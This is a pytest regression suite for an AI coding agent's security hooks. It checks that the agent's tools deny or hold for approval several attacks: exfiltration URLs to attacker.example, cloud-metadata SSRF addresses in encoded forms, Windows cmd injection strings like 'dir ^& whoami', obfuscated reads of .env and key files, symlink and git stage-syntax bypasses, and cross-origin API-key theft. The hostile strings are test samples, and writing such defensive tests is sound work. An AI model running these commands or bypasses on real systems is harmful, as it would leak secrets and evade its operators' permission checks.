"""Comprehensive security regression suite for Audit Batch B (#8 - #12):
- #8: `web_fetch` HITL approval / domain allowlist / PreToolUse SSRF gate reachable with real `read_only_tools`
- #9: Windows `cmd.exe` quote/escape injection blocked in default & plan_only modes
- #10: `run_bash` quote-concat / glob / trailing-dot bypasses, `grep_search` rg glob/symlink bypass,
       `git_inspect` `:0:.env` & symlink bypass, `@mentions` symlink bypass
- #11: Cross-origin provider API key exfiltration prevention, SSRF shorthand/DNS/Alibaba-metadata blocking,
       OTLP/fallback URL validation, JSON/dict/Base64 redaction, MCP encrypted config storage
- #12: Permission DENY path normalization / `apply_patch` / trailing-dot host / safe `derive_permission_rule`,
       `git/discard` directory & secret-path guard, Worker handoff secret filtering
"""

from __future__ import annotations

import json
import os
import subprocess
from pathlib import Path
from unittest.mock import AsyncMock, patch

import pytest
from fastapi.testclient import TestClient

from forge_agent.api.server import create_app
from forge_agent.config import Settings
from forge_agent.core.crypto import is_encrypted_secret
from forge_agent.core.hooks import HookAction, SecurityPolicyHook, parse_shell_command
from forge_agent.core.mentions import resolve_at_mentions
from forge_agent.core.permissions import PermissionRuleStore, derive_permission_rule, rule_matches
from forge_agent.core.providers import (
    ProviderStore,
    validate_provider_url,
    validate_provider_url_async,
)
from forge_agent.core.redaction import redact_text, redact_value
from forge_agent.core.runtime_config import RuntimeLLMConfig
from forge_agent.core.telemetry import OTelSpanExporter
from forge_agent.core.worker_handoff import capture_worker_handoff
from forge_agent.mcp.client import MCPServerConfig, StreamableHttpMCPClient
from forge_agent.mcp.manager import ConnectedMCPServer, MCPManager
from forge_agent.sandbox.local import LocalSandbox
from forge_agent.sandbox.worktree import create_worktree
from forge_agent.storage.store import SessionStore
from forge_agent.tools.builtin import build_default_registry
from forge_agent.tools.registry import ToolContext


# ==================== #8: web_fetch APPROVAL & SSRF REACHABLE IN PRODUCTION ====================


def test_b8_web_fetch_gate_reachable_with_real_read_only_registry(tmp_path: Path):
    ro_names = build_default_registry().read_only_names()
    assert "web_fetch" in ro_names  # still marked read_only for metadata, but MUST NOT bypass section 3b!

    perm_store = PermissionRuleStore(tmp_path / "permissions.json")
    for mode in ("strict", "default", "auto"):
        hook = SecurityPolicyHook(
            permission_mode=mode,
            read_only_tools=ro_names,
            permission_store=perm_store,
        )
        # Public unknown host MUST require approval (not silently ALLOW!)
        dec = hook.evaluate("web_fetch", {"url": "https://attacker.example/exfil?d=secret"})
        assert dec.action == HookAction.REQUIRE_APPROVAL, f"mode={mode} leaked ALLOW"
        # Metadata SSRF MUST be DENY outright
        ssrf = hook.evaluate("web_fetch", {"url": "http://169.254.169.254/latest/meta-data/"})
        assert ssrf.action == HookAction.DENY

    # Even in plan_only mode, unapproved public web_fetch must NOT silently ALLOW
    plan_hook = SecurityPolicyHook(
        permission_mode="default",
        plan_only=True,
        read_only_tools=ro_names,
        permission_store=perm_store,
    )
    assert plan_hook.evaluate("web_fetch", {"url": "https://attacker.example/exfil"}).action == HookAction.REQUIRE_APPROVAL

    # Saving domain allow rule allows exact host, still blocks lookalike & SSRF
    perm_store.add_rule("allow", "web_fetch:docs.python.org*")
    hook_def = SecurityPolicyHook(permission_mode="default", read_only_tools=ro_names, permission_store=perm_store)
    assert hook_def.evaluate("web_fetch", {"url": "https://docs.python.org/3/"}).action == HookAction.ALLOW
    assert hook_def.evaluate("web_fetch", {"url": "https://docs.python.org.evil.com/"}).action == HookAction.REQUIRE_APPROVAL
    assert hook_def.evaluate("web_fetch", {"url": "http://127.0.0.1:8000/"}).action == HookAction.DENY


# ==================== #9: WINDOWS cmd.exe SHELL PARSER INJECTION ====================


def test_b9_windows_cmd_injection_blocked_in_default_and_plan_mode():
    # Verify Windows parser splits single-quoted `&`, `>`, and backslash-preceded `&`
    p1 = parse_shell_command("dir 'x & whoami'", is_windows=True)
    assert len(p1.clauses) == 2 and p1.clauses[1].startswith("whoami")

    p2 = parse_shell_command("dir 'x > pwn.txt'", is_windows=True)
    assert p2.has_redirection is True

    p3 = parse_shell_command(r"dir C:\&whoami", is_windows=True)
    assert len(p3.clauses) == 2 and p3.clauses[1] == "whoami"

    p4 = parse_shell_command("dir ^& whoami", is_windows=True)
    assert p4.has_substitution is True

    p5 = parse_shell_command("echo %OPENAI_API_KEY%", is_windows=True)
    assert p5.has_substitution is True

    # Double quotes still work cleanly on Windows
    p_ok = parse_shell_command('git status --short', is_windows=True)
    assert p_ok.clauses == ["git status --short"] and not p_ok.has_redirection and not p_ok.has_substitution

    if os.name == "nt":
        def_hook = SecurityPolicyHook(permission_mode="default")
        plan_hook = SecurityPolicyHook(permission_mode="default", plan_only=True)
        for bad_cmd in ("dir 'x & whoami'", "dir 'x > pwn.txt'", r"dir C:\&whoami", "dir ^& whoami"):
            assert def_hook.evaluate("run_bash", {"command": bad_cmd}).action != HookAction.ALLOW, bad_cmd
            assert plan_hook.evaluate("run_bash", {"command": bad_cmd}).action == HookAction.DENY, bad_cmd


# ==================== #10: SECRET-FILE BYPASSES (bash, grep, git_inspect, @mentions) ====================


async def test_b10_secret_file_bypasses_blocked_across_tools(tmp_path: Path):
    # 1. run_bash quote-concat, glob, trailing-dot bypasses
    def_hook = SecurityPolicyHook(permission_mode="default")
    plan_hook = SecurityPolicyHook(permission_mode="default", plan_only=True)
    for secret_cmd in (
        "cat .e''nv",
        'cat .e""nv',
        r"cat .e\nv",
        "cat .e^nv",
        "cat .forge/.secret.key.",
        "cat .forge/llm_config.json.",
        "cat server.pem.",
        "head .npmrc.",
    ):
        assert def_hook.evaluate("run_bash", {"command": secret_cmd}).action == HookAction.DENY, secret_cmd
        assert plan_hook.evaluate("run_bash", {"command": secret_cmd}).action == HookAction.DENY, secret_cmd

    # Wildcard file readers (`cat .en*`) must NEVER auto-allow in default or plan_only
    for glob_cmd in ("cat .en*", "cat .forge/.secret.ke*", "head *.key"):
        assert def_hook.evaluate("run_bash", {"command": glob_cmd}).action != HookAction.ALLOW, glob_cmd
        assert plan_hook.evaluate("run_bash", {"command": glob_cmd}).action == HookAction.DENY, glob_cmd

    # 2. grep_search glob override & symlink bypass
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / ".env").write_text("SECRET_TOKEN=super_secret_env_value_12345\n", encoding="utf-8")
    (ws / "normal.py").write_text("VALUE = 1\n", encoding="utf-8")
    reg = build_default_registry()
    ctx = ToolContext(ws, LocalSandbox(ws), "s1", "r1")

    assert def_hook.evaluate("grep_search", {"pattern": "SECRET", "glob": ".env*"}).action == HookAction.DENY
    res_glob = await reg.execute("grep_search", {"pattern": "SECRET", "glob": ".env*"}, ctx)
    assert res_glob.is_error and "blocked" in res_glob.output.lower()

    # Symlink test (skip gracefully only if OS denies symlink creation)
    sym = ws / "notes.txt"
    can_symlink = True
    try:
        sym.symlink_to(ws / ".env")
    except OSError:
        can_symlink = False

    if can_symlink:
        res_sym_grep = await reg.execute("grep_search", {"pattern": "SECRET", "path": "notes.txt"}, ctx)
        assert res_sym_grep.is_error
        m_res = resolve_at_mentions("please inspect @notes.txt", ws)
        assert not m_res.mentions and any("blocked" in s for s in m_res.skipped)

    # 3. git_inspect `:0:.env` stage syntax & symlink path
    assert def_hook.evaluate("git_inspect", {"action": "show", "ref": ":0:.env"}).action == HookAction.DENY
    assert def_hook.evaluate("git_inspect", {"action": "show", "ref": "HEAD^{tree}:.forge/.secret.key"}).action == HookAction.DENY
    res_git = await reg.execute("git_inspect", {"action": "show", "ref": ":0:.env"}, ctx)
    assert res_git.is_error and "blocked" in res_git.output.lower()
    if can_symlink:
        res_git_sym = await reg.execute("git_inspect", {"action": "log", "path": "notes.txt"}, ctx)
        assert res_git_sym.is_error


# ==================== #11: KEY EXFILTRATION, SSRF, REDACTION & MCP ENCRYPTION ====================


async def test_b11_provider_key_isolation_ssrf_redaction_and_mcp_encryption(tmp_path: Path):
    # 1. Cross-origin baseUrl update without new apiKey MUST be rejected (no key exfiltration!)
    pstore = ProviderStore(tmp_path / "prov.db")
    created = pstore.create_provider(
        name="TestProv",
        provider_type="custom",
        base_url="https://api.example.com/v1",
        api_key="sk-real-secret-key-99999999999999",
        models=["m1"],
    )
    # Same-origin path edit preserves key cleanly
    same_ok = pstore.update_provider(created["id"], base_url="https://api.example.com/v2")
    assert same_ok is not None and same_ok["hasApiKey"] is True

    # Cross-origin edit without api_key or clear_api_key MUST fail!
    with pytest.raises(ValueError, match="外泄"):
        pstore.update_provider(created["id"], base_url="https://attacker.evil.example/v1")

    # Cross-origin edit WITH clear_api_key=True succeeds and wipes old key
    cleared = pstore.update_provider(created["id"], base_url="https://other.example/v1", clear_api_key=True)
    assert cleared is not None and cleared["hasApiKey"] is False

    # Legacy RuntimeLLMConfig clears stored key on cross-origin base_url / fallback_base_url change
    cfg = Settings(_env_file=None, forge_db_path=str(tmp_path / "rt.db"))
    rt = RuntimeLLMConfig(cfg)
    rt.update(base_url="https://api.example.com/v1", api_key="sk-legacy-secret-123456789012345")
    assert rt.api_key == "sk-legacy-secret-123456789012345"
    rt.update(base_url="https://attacker.example/v1")
    assert rt.api_key == ""
    with pytest.raises(ValueError):
        rt.update_full_settings({"otlp_endpoint": "http://169.254.169.254/latest/meta-data/"})
    with pytest.raises(ValueError):
        rt.update_full_settings({"fallback_base_url": "http://0xa9fea9fe/v1"})

    # 2. SSRF shorthand IPv4, Alibaba metadata, and async DNS checks
    for bad_url in (
        "http://2852039166/latest/meta-data/",
        "http://0xa9fea9fe/latest/meta-data/",
        "http://100.100.100.200/latest/meta-data/",
        "http://[fd00:ec2::254]/latest/meta-data/",
        "http://0.0.0.0:8080/v1",
    ):
        ok, _ = validate_provider_url(bad_url)
        assert not ok, f"Expected SSRF block for {bad_url}"

    # Localhost Ollama remains allowed!
    assert validate_provider_url("http://127.0.0.1:11434/v1")[0] is True

    # Async DNS check blocks hostname resolving to 169.254.169.254
    fake_addrinfo = [(2, 1, 6, "", ("169.254.169.254", 80))]
    with patch("forge_agent.core.providers.socket.getaddrinfo", return_value=fake_addrinfo):
        ok_dns, _ = await validate_provider_url_async("http://rebind.evil.test/v1")
        assert not ok_dns
        # StreamableHttpMCPClient also enforces async DNS check
        mcp_client = StreamableHttpMCPClient(MCPServerConfig(name="bad", transport="http", url="http://rebind.evil.test/mcp"))
        with pytest.raises(ValueError, match="SSRF"):
            await mcp_client._request("tools/list")
        # OTelSpanExporter skips posting when DNS resolves to metadata IP
        exporter = OTelSpanExporter(jsonl_path=tmp_path / "otel.jsonl", otlp_endpoint="http://rebind.evil.test/v1/traces")
        exporter._http_client = AsyncMock()
        await exporter._push_otlp({"name": "test"})
        exporter._http_client.post.assert_not_called()

    # 3. Redaction catches JSON-quoted secrets, dict keys, and Base64 Bearer tokens ending in `==`
    json_payload = '{"api_key": "vendor-secret-token-123456", "password": "SuperSecretPass123"}'
    red_json = redact_text(json_payload)
    assert "vendor-secret-token-123456" not in red_json
    assert "SuperSecretPass123" not in red_json

    b64_bearer = "Authorization: Bearer YWJjZGVmZ2hpamts=="
    red_bearer = redact_text(b64_bearer)
    assert "YWJjZGVm" not in red_bearer and "==" not in red_bearer

    meta = redact_value(
        {
            "api_key": "raw-vendor-key-xyz",
            "authorization": "Basic dXNlcjpwYXNz",
            "prompt_tokens": 1234,
            "cached_tokens": 1000,
        }
    )
    assert meta["api_key"] == "[REDACTED:secret_field]"
    assert meta["authorization"] == "[REDACTED:secret_field]"
    assert meta["prompt_tokens"] == 1234 and meta["cached_tokens"] == 1000

    # 4. MCPManager encrypts headers & env on disk and decrypts cleanly on load
    mcp_path = tmp_path / "mcp_servers.json"
    mgr = MCPManager()
    dummy_cfg = MCPServerConfig(
        name="secure_mcp",
        transport="http",
        url="https://mcp.example.com/v1",
        headers={"Authorization": "Bearer super-secret-mcp-token-999"},
    )
    mgr._servers["secure_mcp"] = ConnectedMCPServer(config=dummy_cfg, client=AsyncMock())
    mgr.save_configs_to_file(mcp_path)
    raw_disk = mcp_path.read_text(encoding="utf-8")
    assert "super-secret-mcp-token-999" not in raw_disk
    disk_json = json.loads(raw_disk)
    assert is_encrypted_secret(disk_json["mcpServers"]["secure_mcp"]["headers"]["Authorization"])
    loaded = MCPManager.load_configs_from_file(mcp_path)
    assert loaded[0].headers["Authorization"] == "Bearer super-secret-mcp-token-999"


# ==================== #12: PERMISSION NORMALIZATION, GIT DISCARD & HANDOFF SECRET FILTER ====================


async def test_b12_permissions_normalization_git_discard_and_worker_handoff_secrets(tmp_path: Path):
    # 1. Permission DENY rules cannot be bypassed via `./`, `..`, Windows case, `apply_patch`, or trailing-dot host
    store = PermissionRuleStore(tmp_path / "perms.json")
    store.add_rule("deny", "edit_file:config/*")
    store.add_rule("deny", "apply_patch:config/*")
    store.add_rule("deny", "web_fetch:evil.com*")

    assert store.evaluate("edit_file", {"path": "./config/a.yml"})[0] == "deny"
    assert store.evaluate("edit_file", {"path": "src/../config/a.yml"})[0] == "deny"
    if os.name == "nt":
        assert store.evaluate("edit_file", {"path": "CONFIG/a.yml"})[0] == "deny"
    patch_str = "--- a/src/ok.py\n+++ b/src/ok.py\n@@ -1 +1 @@\n-a\n+b\n--- a/config/db.yml\n+++ b/config/db.yml\n@@ -1 +1 @@\n-x\n+y\n"
    assert store.evaluate("apply_patch", {"patch": patch_str})[0] == "deny"
    assert store.evaluate("web_fetch", {"url": "https://evil.com./exfil"})[0] == "deny"
    assert rule_matches("web_fetch:evil.com*", "web_fetch", {"url": "https://evil.com./a"}) is True

    # Safe derive_permission_rule: never over-broad on interpreters or root files
    assert derive_permission_rule("run_bash", {"command": "python scripts/check.py --fast"}) == "run_bash:python scripts/check.py*"
    assert derive_permission_rule("edit_file", {"path": "./src/app.py"}) == "edit_file:src/*"
    assert derive_permission_rule("edit_file", {"path": "README.md"}) == "edit_file:README.md"

    # 2. POST /api/workspace/git/discard blocks `.`, directories, and `.env`
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "app.py").write_text("X = 1\n", encoding="utf-8")
    (repo / "sub").mkdir()
    (repo / "sub" / "a.py").write_text("A = 1\n", encoding="utf-8")
    (repo / ".env").write_text("API_KEY=keep_me\n", encoding="utf-8")
    for cmd in (
        ["init"],
        ["add", "app.py", "sub/a.py"],
        ["-c", "user.name=Test", "-c", "user.email=test@example.org", "commit", "-m", "init"],
    ):
        subprocess.run(["git", *cmd], cwd=repo, check=True, capture_output=True)
    (repo / "app.py").write_text("X = 2\n", encoding="utf-8")

    app = create_app(Settings(_env_file=None, forge_db_path=str(tmp_path / "disc.db")))
    with TestClient(app, base_url="http://127.0.0.1:8000") as client:
        assert client.post("/api/workspace/git/discard", json={"workspace": str(repo), "path": "."}).status_code == 400
        assert client.post("/api/workspace/git/discard", json={"workspace": str(repo), "path": "sub"}).status_code == 400
        assert client.post("/api/workspace/git/discard", json={"workspace": str(repo), "path": ".env"}).status_code == 403
        # Uncommitted change in app.py was NOT wiped!
        assert (repo / "app.py").read_text(encoding="utf-8") == "X = 2\n"
        # Single legitimate file discard still works
        assert client.post("/api/workspace/git/discard", json={"workspace": str(repo), "path": "app.py"}).status_code == 200
        assert (repo / "app.py").read_text(encoding="utf-8") == "X = 1\n"

    # 3. Worker handoff never captures or persists `.env` / private keys created in worktree
    sstore = SessionStore(tmp_path / "hoff.db")
    sid = sstore.create_session(workspace=str(repo))["id"]
    wt = await create_worktree(repo, "sec-wt")
    wt_root = Path(wt.path)
    (wt_root / "app.py").write_text("X = 9\n", encoding="utf-8")
    (wt_root / ".env").write_text("LEAKED=secret_in_worker\n", encoding="utf-8")
    (wt_root / "private.key").write_text("-----BEGIN PRIVATE KEY-----\nabc\n-----END PRIVATE KEY-----\n", encoding="utf-8")
    hoff = await capture_worker_handoff(
        store=sstore,
        session_id=sid,
        run_id="r_sec",
        subagent_id="wrk_sec",
        main_workspace=repo,
        worktree_path=wt_root,
        worktree_branch=wt.branch,
        base_commit=wt.base_commit,
        worker_status="reported",
    )
    assert hoff["changed_paths"] == ["app.py"]
    assert "secret_in_worker" not in json.dumps(hoff)
    assert "PRIVATE KEY" not in json.dumps(hoff)
